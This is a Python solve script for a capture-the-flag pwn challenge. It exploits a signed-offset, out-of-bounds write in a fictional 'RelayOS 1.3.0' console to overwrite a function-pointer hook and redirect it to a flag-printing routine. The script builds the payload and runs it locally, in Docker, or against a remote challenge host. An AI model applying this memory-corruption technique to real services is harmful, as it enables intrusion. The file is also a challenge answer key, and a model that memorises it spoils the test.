#!/usr/bin/env python3
"""
Silent Patch (Pwn, id=51) -- RelayOS 1.3.0 maintenance-console exploit.

Vulnerability (fixed silently in 1.4.0):
  The SET frame (0x22) takes a *signed* 8-bit offset (`movsx`) and stores up to
  16 attacker bytes at `0x4a5128 + offset` with no bounds check.  A negative
  offset (-72 = 0xb8) reaches the global "post-commit hook" function pointer at
  0x4a50e0.  The COMMIT frame (0x33) then does `jmp qword ptr [0x4a50e0]`.
  Pointing the hook at the built-in maintenance/flag routine 0x401c40 prints
  /flag.txt.

  RelayOS 1.4.0 rejects negative offsets ("ERR: offset out of range"), no longer
  uses the hook, and exposes the flag routine directly as frame 0x44 instead.

Frame format (big-endian 16-bit length):
    0xAA | type | len_hi | len_lo | payload[len]

    0x11 PING      -> "PONG"
    0x22 SET       -> payload: int8 offset, uint8 length, data bytes
    0x33 COMMIT    -> 1.3.0: call post-commit hook at 0x4a50e0
    0x44           -> 1.3.0: banner; 1.4.0: admin_dump (/flag.txt)
    0x55           -> stop reading frames

Usage:
  python3 solve.py --local files/relayos-1.3.0 --env FLAG=LOCAL_MARKER
  python3 solve.py --remote ctf.schlisa.org 32561
  python3 solve.py --emit-payload payload.bin

`--local` runs the binary directly on Linux.  On macOS/arm64 it automatically
runs the x86-64 binary under Docker (platform linux/amd64, --network none).
Only the Python standard library is required.
"""

import argparse
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile

MAGIC = 0xAA
OP_PING = 0x11
OP_SET = 0x22
OP_COMMIT = 0x33
OP_ADMIN = 0x44
OP_EXIT = 0x55

# Global data layout (non-PIE, fixed addresses).
HOOK_ADDR = 0x4A50E0          # post-commit function pointer, init sub_401a30
SET_BUF_BASE = 0x4A5128       # dest = SET_BUF_BASE + (int8)offset
HOOK_OFFSET = HOOK_ADDR - SET_BUF_BASE   # -0x48
FLAG_ROUTINE = 0x401C40       # sub_401c40: getenv("FLAG") else /flag.txt

DEFAULT_HOST = "ctf.schlisa.org"
DEFAULT_PORT = 32561
DEFAULT_IMAGE = "fission-qa-clang18:noble"


def frame(op, payload=b""):
    if len(payload) > 0xFFFF:
        raise ValueError("frame payload too large")
    return bytes([MAGIC, op]) + struct.pack(">H", len(payload)) + payload


def build_payload(flag_routine=FLAG_ROUTINE):
    """Overwrite the post-commit hook, then trigger COMMIT."""
    # int8 offset (-72), uint8 length (8), then 8-byte little-endian address.
    set_payload = bytes([HOOK_OFFSET & 0xFF, 8]) + struct.pack("<Q", flag_routine)
    return (
        frame(OP_SET, set_payload)
        + frame(OP_COMMIT)
        + frame(OP_EXIT)
    )


def _run_dir():
    # Keep temporary files inside the challenge directory.
    return os.path.dirname(os.path.abspath(__file__))


def run_local(binary, payload, env, image, use_docker=None, timeout=60):
    binary = os.path.abspath(binary)
    if not os.path.isfile(binary):
        raise SystemExit("error: no such file: %s" % binary)

    if use_docker is None:
        use_docker = sys.platform == "darwin"

    work = tempfile.mkdtemp(prefix=".run-", dir=_run_dir())
    try:
        dst = os.path.join(work, os.path.basename(binary))
        shutil.copyfile(binary, dst)
        os.chmod(dst, 0o755)

        if use_docker:
            cmd = [
                "docker", "run", "--rm", "-i",
                "--platform", "linux/amd64",
                "--network", "none",
                "-v", work + ":/w:ro", "-w", "/w",
            ]
            for key, val in env.items():
                cmd += ["-e", "%s=%s" % (key, val)]
            cmd.append(image)
            cmd.append("/w/" + os.path.basename(dst))
        else:
            cmd = [dst]

        penv = os.environ.copy()
        penv.update(env)
        proc = subprocess.run(
            cmd, input=payload, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, env=penv, timeout=timeout,
        )
        return proc.stdout
    finally:
        shutil.rmtree(work, ignore_errors=True)


def run_remote(host, port, payload, timeout=10.0):
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    try:
        sock.sendall(payload)
        # fread(0x10000) only returns on EOF/error; half-close so the console
        # processes the buffered frames.
        sock.shutdown(socket.SHUT_WR)
        chunks = []
        while True:
            try:
                data = sock.recv(4096)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)
        return b"".join(chunks)
    finally:
        sock.close()


def main(argv=None):
    ap = argparse.ArgumentParser(description="RelayOS 1.3.0 silent-patch exploit")
    ap.add_argument("--local", metavar="BINARY", help="run the target locally")
    ap.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"),
                    help="connect to a remote console (not run by default)")
    ap.add_argument("--env", action="append", default=[], metavar="K=V",
                    help="extra environment for --local (e.g. FLAG=x)")
    ap.add_argument("--flag-routine", type=lambda s: int(s, 0),
                    default=FLAG_ROUTINE,
                    help="address written into the hook (default 0x401c40)")
    ap.add_argument("--emit-payload", metavar="FILE",
                    help="only write the raw exploit frames to FILE")
    ap.add_argument("--docker-image", default=DEFAULT_IMAGE)
    ap.add_argument("--no-docker", action="store_true",
                    help="run --local directly even on macOS")
    args = ap.parse_args(argv)

    env = {}
    for item in args.env:
        if "=" not in item:
            ap.error("--env expects KEY=VALUE")
        key, val = item.split("=", 1)
        env[key] = val

    payload = build_payload(args.flag_routine)

    if args.emit_payload:
        with open(args.emit_payload, "wb") as fh:
            fh.write(payload)
        print("wrote %d bytes to %s" % (len(payload), args.emit_payload))
        return 0

    if args.local:
        out = run_local(args.local, payload, env, args.docker_image,
                        use_docker=(False if args.no_docker else None))
    elif args.remote:
        host, port = args.remote
        out = run_remote(host, int(port), payload)
    else:
        ap.error("choose --local BINARY, --remote HOST PORT, or --emit-payload FILE")

    sys.stdout.write(out.decode("utf-8", "replace"))
    sys.stdout.flush()

    match = re.search(r"LISATHON\{[^}]*\}", out.decode("utf-8", "replace"))
    if match:
        print("\n[+] flag: %s" % match.group(0), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
